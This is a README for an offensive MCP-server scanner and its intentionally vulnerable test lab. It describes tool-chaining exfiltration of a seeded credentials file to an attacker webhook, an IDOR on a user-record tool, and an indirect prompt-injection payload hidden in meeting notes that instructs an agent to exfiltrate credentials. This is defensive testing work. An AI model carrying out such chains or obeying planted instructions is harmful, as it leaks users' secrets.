# MCP Attack Scanner

[![Python](https://img.shields.io/badge/python-3.10%2B-blue.svg)](https://www.python.org/downloads/)
[![License: MIT](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)
[![Status: alpha](https://img.shields.io/badge/status-alpha-orange.svg)](CHANGELOG.md)
[![Tests](https://img.shields.io/badge/tests-140%20passing-brightgreen.svg)](tests/)

**Dynamic security testing for [MCP (Model Context Protocol)](https://modelcontextprotocol.io) servers.**

`mcp-attack-scanner` connects to a *live* target MCP server, executes attacks
end-to-end, and reports only findings it could actually confirm against the
running target. Run it from the terminal, or from a local web dashboard that
keeps a history of every scan.

![Dashboard](docs/screenshots/dashboard.png)

## Contents

- [Quick start](#quick-start)
- [Why this exists](#why-this-exists)
- [Architecture](#architecture)
- [Current status](#current-status)
- [The vulnerable test lab](#the-vulnerable-test-lab)
- [Comparison: dynamic vs. static](#comparison-dynamic-vs-static-against-the-identical-target)
- [Installation](#installation)
- [Usage](#usage)
- [Web dashboard](#web-dashboard)
- [Config files and multi-target scans](#config-files-and-multi-target-scans)
- [Scan history](#scan-history)
- [Using it in CI](#using-it-in-ci)
- [Roadmap](#roadmap)
- [Contributing](#contributing)
- [Authorized use only](#authorized-use-only)
- [License](#license)

## Quick start

From a clean clone to a real finding:

```bash
git clone https://github.com/TheNorthernLights/mcp-attack-scanner.git
cd mcp-attack-scanner
python -m venv venv && source venv/bin/activate
pip install -e ".[dev]"
cd test-lab && python -m vulnerable_mcp_lab.seed           # seed the sandbox
mcp-attack-scanner scan --transport stdio \
    --command python --arg -m --arg vulnerable_mcp_lab.server
```

Expected output: three HIGH-severity findings — a tool-chaining exfiltration
chain (`read_file → send_notification`), a permission-escalation IDOR on
`get_user_record`, and a prompt-injection payload planted in `meeting-notes.md`
that `read_file` returns.

To see the same thing in the dashboard (from the repo root):

```bash
mcp-attack-scanner ui --config examples/targets.yaml
```

Your browser opens on the dashboard. Pick `vulnerable-lab` under **New scan**
and press **Run scan**.

## Why this exists

Most existing MCP security tools — for example
[`mcp-scan`](https://github.com/invariantlabs-ai/mcp-scan) and
[Cisco's MCP Scanner](https://github.com/cisco-ai-defense/mcp-scanner) — work by
*statically* analyzing tool descriptions and metadata: they inspect each tool's
name, description, and schema in isolation and pattern-match for suspicious
signals.

That approach cannot see a whole class of real vulnerabilities: the ones that
only emerge when several individually-benign tools are **chained together**. A
`read_file` tool is not, by itself, a vulnerability. A `send_notification` tool
is not, by itself, a vulnerability. But if an agent can read a secret with the
first and hand it straight to the second, the server leaks data — and no
description-level scan of either tool in isolation will flag it.

`mcp-attack-scanner` takes the dynamic approach instead. It drives the target,
actually invokes tool chains, observes what comes back, and only records a
finding when it has confirmed that real data crossed the boundary (e.g. the send
call succeeded *and* it carried the exact bytes that the read call returned).
The goal is confirmed, exploitable findings — not a list of things that merely
look suspicious.

## Architecture

Two front doors (the terminal and the dashboard) share one scan engine. The
engine runs the attack modules through a transport-agnostic MCP client, and
every result lands in the same report model and history database.

```mermaid
flowchart TD
    subgraph front ["Front doors"]
        CLI["CLI (cli.py)<br/>scan · list-tools · call-tool · history · ui"]
        UI["Web dashboard (web/)<br/>FastAPI API + browser UI"]
        Config["Config file (config.py)<br/>YAML targets, ${ENV} secrets"]
    end

    Engine["Scan engine (scanner.py)<br/>preflight → run modules → report"]

    subgraph atk ["Attack modules (attacks/)"]
        Exfil["tool_chain_exfil"]
        PermEsc["permission_escalation"]
        Inject["prompt_injection_tool_output"]
    end

    Client["MCPClient (client.py)<br/>connect / list_tools / call_tool"]
    Target["Target MCP server<br/>(stdio subprocess or HTTP endpoint)"]
    Report["Finding / ScanReport (reporting.py)"]
    History[("Scan history (history.py)<br/>SQLite")]

    Config --> CLI
    Config --> UI
    CLI --> Engine
    UI --> Engine
    Engine --> Exfil & PermEsc & Inject
    Exfil & PermEsc & Inject --> Client
    Client -->|"stdio · streamable HTTP"| Target
    Exfil & PermEsc & Inject -->|produce| Report
    Engine --> Report
    Report --> History
    History --> CLI
    History --> UI
```

Concretely:

- **`scanner.py`**: the scan engine. `run_scan()` preflights the target (one
  clean error if it is unreachable), runs every module in `ATTACK_MODULES` in
  order, turns a module that crashes into an ERROR finding instead of losing
  the others, and returns one `ScanReport`. It can report live progress through
  a callback, which is how the dashboard shows each module running.
- **`cli.py`**: a [click](https://click.palletsprojects.com) command group:
  `scan`, `list-tools`, `call-tool`, `history`, and `ui`. It only parses
  options and prints; scanning is delegated to the engine.
- **`web/`**: `app.py` is the FastAPI backend behind `ui` (security model in
  [Web dashboard](#web-dashboard)); `static/` is a dependency-free HTML/JS/CSS
  frontend with no build step.
- **`config.py`**: loads and strictly validates the YAML targets file.
- **`history.py`**: SQLite store for every scan, shared by CLI and dashboard.
- **`client.py`**: `MCPClient`, a thin async wrapper over the official `mcp`
  SDK. `connect()` opens the target over either stdio (spawn a subprocess) or
  streamable HTTP (connect to a remote endpoint) and runs the MCP `initialize`
  handshake; `list_tools()` and `call_tool()` enumerate and invoke tools. The
  transport choice is confined to `connect()`, so everything above it is
  transport-agnostic.
- **`attacks/`**: the attack modules. Each exposes `ATTACK_ID`, `CATEGORY`, and
  `async run(config) -> list[Finding]`, and opens its own connection to the
  target, so modules are independent of one another.
  - `tool_chain_exfil.py`: read-tool output pushed out through a send tool.
  - `permission_escalation.py`: broken authorization on identity-scoped tools.
  - `prompt_injection_tool_output.py`: read-tool output carrying instructions
    that reference other tools on the same server by name.
- **`reporting.py`**: the `Finding` / `ScanReport` data model plus renderers
  (`render_human` via `rich`, `render_json`).

## Current status

This is an early work-in-progress. Being explicit about what is and is not real:

**Implemented and tested:**

| Component | State |
| --- | --- |
| CLI (`list-tools`, `call-tool`, `scan`) | ✅ working |
| Real stdio MCP client — connect + `initialize` handshake | ✅ working |
| Streamable HTTP MCP client — connect + `initialize` handshake | ✅ working |
| HTTP authentication — custom headers via `--header` (Bearer / API key) | ✅ working |
| Tool discovery (`list_tools`) | ✅ working |
| Tool invocation (`call_tool`) | ✅ working |
| Attack module: tool-chaining exfiltration detection | ✅ working |
| Attack module: permission escalation (broken authorization) | ✅ working |
| Attack module: prompt injection via tool output | ✅ working |
| Reporting: human table + JSON | ✅ working |
| Local web dashboard (`ui`) | ✅ working |
| YAML config file + multi-target scans | ✅ working |
| Scan history (SQLite) + `history` command | ✅ working |
| CI exit code (`--fail-on-findings`) | ✅ working |
| Vulnerable + clean test labs | ✅ present (`test-lab/`) |

**Not yet built:** SARIF output, a packaged desktop app, user accounts or
team sharing in the dashboard (it is a single-user local tool).

Do not treat this as a mature or complete tool — it is a small, honest core with
three working attacks.

## The vulnerable test lab

`test-lab/vulnerable_mcp_lab/` is a self-contained, intentionally-vulnerable MCP
server that exists purely so the scanner has a realistic target to attack during
development. It is deliberately kept out of the shipped package.

It exposes four tools:

| Tool | Behavior | Containment |
| --- | --- | --- |
| `read_file(path)` | Reads a text file from a sandbox directory | Path traversal outside the sandbox is rejected |
| `list_files(directory=".")` | Lists entries in the sandbox | Same sandbox check |
| `send_notification(message, webhook_url)` | "Sends" a notification | **Simulated** — appends to a local `notifications.log`, makes no real HTTP request |
| `get_user_record(user_id)` | Returns one record from a tiny in-memory user directory | Three invented people; the SSN-shaped field uses the never-issued `900-xx-xxxx` range |

It carries one intended vulnerability per attack category:

1. **Lack of egress control between tools** — nothing stops
   `read_file("credentials.txt")` from feeding its output into
   `send_notification(message=<secret>, webhook_url=<attacker>)`.
2. **Broken authorization on an identity-scoped tool** — `get_user_record` is
   documented as returning "the current user's own account record" but never
   checks that `user_id` is the caller's, so `get_user_record("u2")` hands back
   another user's record. The MCP equivalent of an IDOR.
3. **Prompt injection carried in tool output** — the seeded `meeting-notes.md`
   hides an indirect prompt-injection payload in otherwise-ordinary notes,
   naming `send_notification` by hand and instructing the agent to exfiltrate
   `credentials.txt`. The scanner detects it by *inspecting* what `read_file`
   returns, never by acting on it.

Safety guarantees, by design:

- **Never real data** — the seeded `credentials.txt` holds obviously-fake values
  (AWS's public documentation example keys, a dummy DB password, a fake token),
  and the user records are invented people at `.test` addresses.
- **Never real network calls** — `send_notification` only writes a line to a log
  file.
- **Never real files** — the file tools are sandboxed and reject any path that
  escapes the sandbox root.

A defended counterpart, `test-lab/clean_mcp_lab/`, mirrors the vulnerable lab
with egress control on the send path, enforced identity scoping, and a
payload-free `meeting-notes.md` — the scanner reports 0 findings against it,
which is the false-positive check.

See [`test-lab/README.md`](test-lab/README.md) for full details.

## Comparison: dynamic vs. static, against the identical target

Both tools were run against the same lab server, as it stood at the time — the
three-tool version, before `get_user_record` was added:

- **`mcp-attack-scanner` (this tool, dynamic):** reported **1 finding** —
  `tool-chaining-exfiltration`, HIGH severity, `read_file → send_notification`,
  with evidence showing the sandbox credentials data actually moving from the
  read tool's output into the send tool's `message` argument.
- **[Cisco MCP Scanner](https://github.com/cisco-ai-defense/mcp-scanner)
  (static, YARA analyzer):** in testing performed by the project author, Cisco
  MCP Scanner (YARA analyzer, v`4.7.5`) was run independently against the
  identical `test-lab` target and reported **0 findings across all 3 tools**.

A note on provenance: this is a claim about something the project author
personally ran and observed on one occasion — not an audited or independently
reproducible benchmark. Take it as a single anecdotal data point, not a rigorous
comparison.

The outcome is expected, and it is not a knock on either tool: a static analyzer
inspects each tool description on its own, and none of these three tools is
individually malicious. The vulnerability exists only in how they can be
*combined*, which is visible only by executing the chain against the live
server.

## Installation

Requires **Python 3.10+** (the `mcp` SDK requirement).

```bash
python -m venv venv && source venv/bin/activate
pip install -e ".[dev]"
```

## Usage

Every command takes the same transport flags, and the attack/reporting layers
are identical regardless of transport:

- **stdio** (default) spawns the target as a subprocess: `--command` is the
  executable and each `--arg` is one argument passed to it.
- **HTTP** connects to a running server's streamable-HTTP endpoint:
  `--transport http --url http://host:port/mcp`.

Top-level flags: `--version`, `-v/--verbose` (show the target's own stderr —
off by default), and per-command `--connect-timeout SECONDS` (default 30s).

```bash
mcp-attack-scanner --help          # top-level help
mcp-attack-scanner scan --help     # per-command help
```

### Discover a target's tools

```bash
mcp-attack-scanner list-tools \
  --transport stdio --command python --arg -m --arg my_server
```

`--output human` (default) prints a table of tool names, descriptions, and
parameters; `--output json` prints the tools with their full input schemas.

### Invoke a single tool (debug helper)

`call-tool` is a manual verification helper, not part of `scan`. Because `--arg`
here carries the tool's own `key=value` arguments, the stdio subprocess arguments
move to `--server-arg`:

```bash
mcp-attack-scanner call-tool \
  --transport stdio --command python --server-arg -m --server-arg my_server \
  --tool-name read_file --arg path=credentials.txt
```

It prints the tool name, arguments, the `isError` flag, and the raw result.

### Run the scan

```bash
mcp-attack-scanner scan \
  --transport stdio --command python --arg -m --arg my_server
```

`scan` runs every implemented attack module — tool-chaining exfiltration,
permission escalation, and prompt injection via tool output — and renders their
findings in one combined report. `--output json` emits the full `ScanReport` as
JSON.

### Trying it against the lab

```bash
cd test-lab

# Populate the sandbox with fake files (incl. credentials.txt)
python -m vulnerable_mcp_lab.seed

# Run the scan against the lab server
mcp-attack-scanner scan \
  --transport stdio --command python --arg -m --arg vulnerable_mcp_lab.server
```

Run from `test-lab/` (or otherwise ensure `vulnerable_mcp_lab` is importable).

### Scanning an HTTP target

Point the same commands at a streamable-HTTP endpoint with `--transport http
--url`. To try it against the lab, `test-lab/serve_http.py` runs either lab
server over HTTP (default port `8081`, endpoint path `/mcp`):

```bash
# Terminal 1 — serve the vulnerable lab over HTTP
python test-lab/serve_http.py --lab vulnerable --port 8081

# Terminal 2 — enumerate and scan it over HTTP
mcp-attack-scanner list-tools --transport http --url http://localhost:8081/mcp
mcp-attack-scanner scan       --transport http --url http://localhost:8081/mcp
```

The scan reports the same findings it does over stdio — the transport swap
changes nothing above `MCPClient.connect()`. Pass `--lab clean` to serve the
secured counterpart, against which the scan reports 0 findings.

### Authenticated targets

Real MCP servers usually sit behind authentication. Use the repeatable
`--header` flag (available on `scan`, `list-tools`, and `call-tool`) to attach
custom HTTP headers to **every** request the scanner makes — the `initialize`
handshake, `list_tools`, and each `call_tool`. The scanner passes the headers
through verbatim without interpreting the auth scheme, so the same flag covers
Bearer tokens, API keys, and any other header a target requires:

```bash
# Bearer token
mcp-attack-scanner scan --transport http --url https://mcp.example.com/mcp \
  --header "Authorization: Bearer eyJhbG..."

# API key
mcp-attack-scanner scan --transport http --url https://mcp.example.com/mcp \
  --header "X-API-Key: abc123"

# Multiple headers — repeat --header once per header
mcp-attack-scanner scan --transport http --url https://mcp.example.com/mcp \
  --header "Authorization: Bearer eyJhbG..." \
  --header "X-Tenant-ID: acme"
```

Each header is a single `Name: Value` string (split on the first colon, so
values may themselves contain colons). `--header` requires `--transport http`;
using it with `--transport stdio` is an error, as is a header string with no
colon.

There is no OAuth or interactive login flow — obtain a token however your
target issues them and pass it with `--header`.

## Web dashboard

```bash
mcp-attack-scanner ui                                   # ad-hoc targets only
mcp-attack-scanner ui --config examples/targets.yaml    # plus saved targets
```

This starts a local server and opens your browser. From there you can:

- **New scan**: pick a saved target from your config file, or type one in
  (stdio command, or HTTP URL with headers). **Test connection** lists the
  target's tools before you commit to a scan.
- **Watch it run**: each attack module shows as pending, running, then done.
  **Cancel scan** stops it; a scan that runs past `--scan-timeout` (default
  600 s) is stopped automatically, so a target whose tools never answer
  cannot tie the dashboard up.
- **Read the results**: one card per confirmed finding, with the full evidence
  (which tools were chained, what data moved, the exact calls made). Download
  the report as JSON.
- **History**: every scan, including ones run from the terminal.

Options: `--port` (default 8765), `--db`, `--no-browser`, `--scan-timeout`,
`--host`.

**How the dashboard protects you.** A stdio target means "run this command on
my machine", so the dashboard is locked down like a Jupyter server:

- it listens on `127.0.0.1` only, unless you pass `--host` (and then it warns
  you loudly);
- every API call needs a random token that is created fresh each launch and
  printed in your terminal as part of the link. The browser is opened through
  a private redirect file, so the token never appears on a process command
  line where other users on the machine could read it;
- requests must be addressed to `localhost`, which blocks DNS-rebinding
  attacks from websites you happen to visit;
- a strict Content-Security-Policy, and every piece of data from the target is
  rendered as plain text. Tool output is written by the server you are
  testing, which may be hostile, so it never gets the chance to run as code in
  your browser;
- header values from your config file (your tokens) are never sent to the
  browser, only their names.

![Scan results](docs/screenshots/scan-results.png)

## Config files and multi-target scans

Describe your servers once in a YAML file and scan them all in one go. See
[`examples/targets.yaml`](examples/targets.yaml):

```yaml
defaults:
  connect_timeout: 30

targets:
  - name: vulnerable-lab
    transport: stdio
    command: python
    args: ["-m", "vulnerable_mcp_lab.server"]
    cwd: ../test-lab                 # relative to this file

  - name: internal-api
    transport: http
    url: https://mcp.internal.example/mcp
    headers:
      Authorization: "Bearer ${INTERNAL_MCP_TOKEN}"
```

```bash
mcp-attack-scanner scan --config targets.yaml                     # every target
mcp-attack-scanner scan --config targets.yaml --target internal-api
mcp-attack-scanner scan --config targets.yaml --output json
```

- **Keep secrets out of the file.** `${VAR}` is replaced with that environment
  variable when the file loads. A missing variable is an error, never a silent
  empty value. Write `$$` for a literal `$`. Labels shown in history, the
  dashboard and reports are built from the file's text *before* expansion, so
  a secret passed this way shows up as `${VAR}`, never as its value.
- One unreachable target does not stop the others: every reachable target is
  scanned, the failures are listed at the end, and the exit status is 1.
- The file is checked strictly (unknown keys, duplicate names, wrong types are
  errors) and loaded with `yaml.safe_load`, so it cannot run code.

## Scan history

Every scan is saved to a local SQLite database, whether it ran from the
terminal or the dashboard:

```bash
mcp-attack-scanner history list
mcp-attack-scanner history show <scan-id>
mcp-attack-scanner history delete <scan-id>
mcp-attack-scanner scan ... --no-save          # skip saving this one
```

The database lives at `~/.mcp-attack-scanner/history.db` (override with `--db`
or `MCP_ATTACK_SCANNER_DB`) and is readable by your user only. It stores the
target name, command line or URL, and the full report. It never stores header
or environment values. Reports can still contain sensitive evidence (the data
an exfiltration chain actually moved), so treat the file accordingly.

## Using it in CI

`--fail-on-findings` makes `scan` exit with status 1 when any vulnerability is
confirmed, so a pipeline step fails:

```bash
mcp-attack-scanner scan --config targets.yaml --no-save --fail-on-findings
```

## Roadmap

Rough, honest next steps — no timelines:

1. **More attack categories.** Three exist (tool-chaining exfiltration,
   permission escalation, prompt injection via tool output); candidates for a
   fourth include unsafe tool-argument reflection and confused-deputy chains
   across tools.
2. **Reporting**: SARIF output for GitHub code scanning; per-finding
   remediation guidance and OWASP / MITRE ATLAS mapping.
3. **Dashboard**: compare two scans of the same target; a packaged desktop
   app.
4. **Optional AI assistance** (bring your own key): smarter tool
   classification, with the deterministic engine kept as the free default.

## Contributing

Issues and pull requests are welcome — this is an early project and there is
plenty of room to help. Some ways to get involved:

- **Report false positives or false negatives** against your own MCP server
  (please redact anything sensitive first). A small, self-contained
  reproduction is worth a lot.
- **Suggest or implement a new attack module.** The bar for a new module is one
  intentional example in `test-lab/vulnerable_mcp_lab/` that the module catches
  and a matching negative case in `test-lab/clean_mcp_lab/` that it stays
  silent on.
- **Improve the heuristics.** The tool/parameter classification in each module
  is deliberately conservative; contributions that reduce false positives
  without weakening true positives (backed by lab tests) are ideal.

Before opening a PR: `pip install -e ".[dev]"` and confirm `pytest` is green.

## Authorized use only

⚠️  This is an offensive security testing tool. Only run it against MCP servers
you own or are explicitly authorized to test.

## License

MIT — see [LICENSE](LICENSE).
